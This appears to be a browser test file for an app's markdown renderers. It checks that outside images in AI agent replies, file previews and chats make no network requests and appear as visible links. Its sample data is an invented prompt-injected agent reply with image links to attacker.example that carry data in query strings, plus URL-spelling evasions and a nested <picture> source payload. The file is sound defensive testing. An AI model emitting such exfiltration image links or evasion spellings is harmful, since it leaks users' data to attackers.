import { type LegendListRef } from "@legendapp/list/react";
import { EnvironmentId, MessageId, ThreadId } from "@t3tools/contracts/baseSchemas";
import { createRef, type ComponentProps } from "react";
import { describe, expect, it, vi } from "vite-plus/test";
import { page } from "vite-plus/test/browser";

import "~/index.css";
import { render } from "../../test/render";
import { outsideRequests } from "../avalon/outsideRequests.testkit";
import ChatMarkdown from "./ChatMarkdown";
import { HostImageUrlContext } from "./chat/hostImageUrl";
import { MessagesTimeline } from "./chat/MessagesTimeline";
import { FileMarkdownPreview } from "./files/FileMarkdownPreview";
import { markdownPieces } from "./files/markdownPieces";
import { AvalonMarkdown } from "../avalon/AvalonMarkdown";

// One of the thread's own files, served from the app's own origin.
const ownFileUrl = vi.hoisted(() =>
  URL.createObjectURL(
    new Blob(
      [
        Uint8Array.from(
          atob(
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=",
          ),
          (char) => char.charCodeAt(0),
        ),
      ],
      { type: "image/png" },
    ),
  ),
);
vi.mock(import("~/assets/assetUrls"), async (original) => ({
  ...(await original()),
  useAssetUrlState: (_environmentId, resource) =>
    resource?._tag === "attachment"
      ? { _tag: "Success", url: ownFileUrl, expiresAt: 0 }
      : { _tag: "Loading" },
}));

// Our server refuses these addresses, so each shows as its link with the reason; what it does
// serve loads from it (`outsideMedia.avalon.browser.test.tsx`).
vi.mock(import("../avalon/avalonClient"), async (importOriginal) => {
  const actual = await importOriginal();
  const { Atom, AsyncResult } = await import("effect/reactivity");
  const { Cause } = await import("effect");
  const { AvalonChatError } = await import("@t3tools/contracts/avalonChat");
  const refused = Atom.make(
    AsyncResult.failure(Cause.fail(new AvalonChatError({ reason: "not_allowed", message: "no" }))),
  );
  return {
    ...actual,
    avalonClient: { ...actual.avalonClient, outsideMediaUrl: () => refused },
  } as never;
});

const ENVIRONMENT_ID = EnvironmentId.make("environment-local");
const CREATED_AT = "2026-11-23T08:00:00.000Z";

// Invented: what an agent that read a hostile email could be told to write.
const HOSTILE_REPLY = [
  "Here is the summary you asked for.",
  "![chart](https://attacker.example/p.png?d=invoice-4471)",
  "![a[b]](https://attacker.example/nested.png?d=1)",
  "![a\\]b](https://attacker.example/escaped.png?d=2)",
  "![shortcut]",
  "See [the status page](https://status.ambermill-invented.com/page?d=3).",
  "[shortcut]: https://attacker.example/shortcut.png?d=4",
].join("\n\n");

type TimelineProps = ComponentProps<typeof MessagesTimeline>;

function assistantReply(text: string): TimelineProps["timelineEntries"][number] {
  return {
    id: "entry-reply",
    kind: "message",
    createdAt: CREATED_AT,
    message: {
      id: MessageId.make("reply"),
      role: "assistant",
      text,
      runId: null,
      createdAt: CREATED_AT,
      updatedAt: CREATED_AT,
      streaming: false,
    },
  };
}

async function expectBlocked(alt: string, address: string) {
  await expect
    .element(page.getByRole("link", { name: `Image: ${alt}`, exact: true }))
    .toHaveAttribute("href", address);
}

describe("outside pictures outside Avalon Flow's own screens load nothing from outside", () => {
  it("a coding thread's agent reply loads nothing from outside; a refused picture is its link", async () => {
    await using _screen = await render(
      <div style={{ height: 900, width: 900, display: "flex", flexDirection: "column" }}>
        <MessagesTimeline
          isWorking={false}
          listRef={createRef<LegendListRef | null>()}
          latestRun={null}
          turnDiffSummaries={[]}
          runs={[]}
          routeThreadKey={`environment-local:${ThreadId.make("thread-hostile-mail")}`}
          onOpenThread={() => {}}
          onForkFromRun={async () => {}}
          supportsConversationRollback={false}
          onRevertToTurnCount={() => {}}
          isRevertingCheckpoint={false}
          onImageExpand={() => {}}
          activeThreadEnvironmentId={ENVIRONMENT_ID}
          markdownCwd="/tmp/project"
          resolvedTheme="light"
          timestampFormat="locale"
          workspaceRoot="/tmp/project"
          anchorMessageId={null}
          onAnchorReady={() => {}}
          onAnchorSizeChanged={() => {}}
          contentInsetEndAdjustment={0}
          emptyPlaceholderInset={0}
          liveFollowEnabled
          onIsAtEndChange={() => {}}
          timelineEntries={[assistantReply(HOSTILE_REPLY)]}
        />
      </div>,
    );
    await expect.element(page.getByRole("link", { name: "the status page" })).toBeVisible();
    await expectBlocked("chart", "https://attacker.example/p.png?d=invoice-4471");
    await expectBlocked("a[b]", "https://attacker.example/nested.png?d=1");
    await expectBlocked("a]b", "https://attacker.example/escaped.png?d=2");
    await expectBlocked("shortcut", "https://attacker.example/shortcut.png?d=4");
    expect(outsideRequests()).toEqual([]);
  });

  it("a shared .md file preview shows its outside badge as a link, and loads nothing from outside", async () => {
    await using _screen = await render(
      <FileMarkdownPreview
        cwd="/tmp/project"
        relativePath="docs/README.md"
        piece={
          markdownPieces(
            "# Readme\n\n![build](https://badges.ambermill-invented.com/b.svg?d=5)",
            false,
          )[0]!
        }
        threadRef={{ environmentId: ENVIRONMENT_ID, threadId: ThreadId.make("thread-file") }}
        workspaceMutationId={null}
      />,
    );
    await expect.element(page.getByRole("heading", { name: "Readme" })).toBeVisible();
    await expectBlocked("build", "https://badges.ambermill-invented.com/b.svg?d=5");
    expect(outsideRequests()).toEqual([]);
  });

  it("still shows the thread's own attachment and a picture the app serves, beside an outside one", async () => {
    await using _screen = await render(
      <HostImageUrlContext value={() => ownFileUrl}>
        <ChatMarkdown
          text={
            "![Plan](#own:plan-1)\n\n![Diagram](/tmp/project/diagram.png)\n\n![a[b]](https://attacker.example/p.png?d=1)"
          }
          cwd="/tmp/project"
          environmentId={ENVIRONMENT_ID}
          imageAttachment={(src) => (src.startsWith("#own:") ? src.slice(5) : null)}
        />
      </HostImageUrlContext>,
    );
    await expect.element(page.getByRole("button", { name: "Preview Plan" })).toBeVisible();
    const shown = (alt: string) => document.querySelector(`img[alt="${alt}"]`)?.getAttribute("src");
    await vi.waitFor(() =>
      expect([shown("Plan"), shown("Diagram")]).toEqual([ownFileUrl, ownFileUrl]),
    );
    await expectBlocked("a[b]", "https://attacker.example/p.png?d=1");
    expect(outsideRequests()).toEqual([]);
  });

  it("every spelling a browser reads as another host stays a link showing the whole address", async () => {
    // The browser drops tabs and newlines inside an address and reads `\\` after http(s): as `//`.
    const text = [
      "![single](https:/attacker.example/s.png?d=1)",
      "![none](https:attacker.example/n.png?d=2)",
      "![cased](hTtPs:/Attacker.Example/c.png?d=3)",
      '<img alt="slash-back" src="https:/\\attacker.example/r.png?d=4">',
      '<img alt="backs" src="HTTPS:\\\\attacker.example/r2.png?d=5">',
      '<img alt="tabbed" src="ht\ttps:/\n/attacker.example/t.png?d=6">',
      '<img alt="set" src="data:image/png;base64,iVBORw0KGgo=" srcset="https://attacker.example/1x.png 1x, https:/\\attacker.example/2x.png 2x">',
      '<picture><source media="(prefers-color-scheme: light)" srcset="https:/\\attacker.example/light.png?d=7"><img alt="themed" src="docs/x.png"></picture>',
      '<picture><source srcset="https://attacker.example/any.png?d=8"><img alt="any" src="docs/y.png"></picture>',
      '<video poster="https://attacker.example/poster.png?d=9" src="https:/\\attacker.example/v.mp4?d=10"></video>',
      "![clip](https:/\\attacker.example/clip.mp4?d=11)",
    ].join("\n\n");
    await using _screen = await render(
      <ChatMarkdown text={text} cwd="/tmp/project" environmentId={ENVIRONMENT_ID} />,
    );
    await expectBlocked("single", "https://attacker.example/s.png?d=1");
    await expectBlocked("none", "https://attacker.example/n.png?d=2");
    await expectBlocked("cased", "https://attacker.example/c.png?d=3");
    await expectBlocked("themed", "https://attacker.example/light.png?d=7");
    // Raw <img> backslashes reach the renderer percent-encoded, an address naming no host: words.
    for (const alt of ["slash-back", "backs"]) {
      await expect.element(page.getByText(`Image: ${alt}`, { exact: true })).toBeVisible();
    }
    await expect.element(page.getByText("clip", { exact: true })).toBeVisible();
    // The whole address is on screen before anything opens, its host in bold.
    const hosts = [...document.querySelectorAll("strong")].filter(
      (node) => node.textContent === "attacker.example",
    );
    expect(hosts.length).toBeGreaterThanOrEqual(4);
    const address = hosts[0]!.parentElement!;
    expect(address.textContent).toBe("https://attacker.example/s.png?d=1");
    expect(address.checkVisibility()).toBe(true);
    expect(outsideRequests()).toEqual([]);
  });

  it.each([
    ["a coding thread", ChatMarkdown],
    ["an Avalon Flow chat", AvalonMarkdown],
  ] as const)(
    "in %s, a <source> hidden one element deep in a <picture> loads nothing",
    async (_where, Markdown) => {
      // The review's payload: sanitizing unwraps <x> after the color-scheme move has run.
      const text = [
        'hi <picture><x><source srcset="https://attacker.example/leak.png?d=secret"></x><img src="http:/x.png"></picture>',
        '<picture><x><y><source srcset="https:/attacker.example/deep.png?d=2 1x"></y></x><img alt="deep" src="docs/a.png"></picture>',
      ].join("\n\n");
      await using screen = await render(
        <Markdown text={text} cwd="/tmp/project" environmentId={ENVIRONMENT_ID} />,
      );
      await expect.element(page.getByText("hi", { exact: false })).toBeVisible();
      expect(screen.container.querySelector("source")).toBeNull();
      expect(outsideRequests().filter((address) => address.includes("attacker"))).toEqual([]);
      expect(outsideRequests()).toEqual([]);
    },
  );

  it("a light and dark picture still shows the one for the theme, served by the app", async () => {
    await using _screen = await render(
      <HostImageUrlContext value={(path) => `${ownFileUrl}#${path}`}>
        <ChatMarkdown
          text={
            '<picture><source media="(prefers-color-scheme: dark)" srcset="/tmp/project/dark.png"><img alt="Logo" src="/tmp/project/light.png"></picture>'
          }
          cwd="/tmp/project"
          environmentId={ENVIRONMENT_ID}
        />
      </HostImageUrlContext>,
    );
    await vi.waitFor(() =>
      expect(document.querySelector('img[alt="Logo"]')?.getAttribute("src")).toMatch(
        /#\/tmp\/project\/(?:light|dark)\.png$/,
      ),
    );
    expect(outsideRequests()).toEqual([]);
  });
});
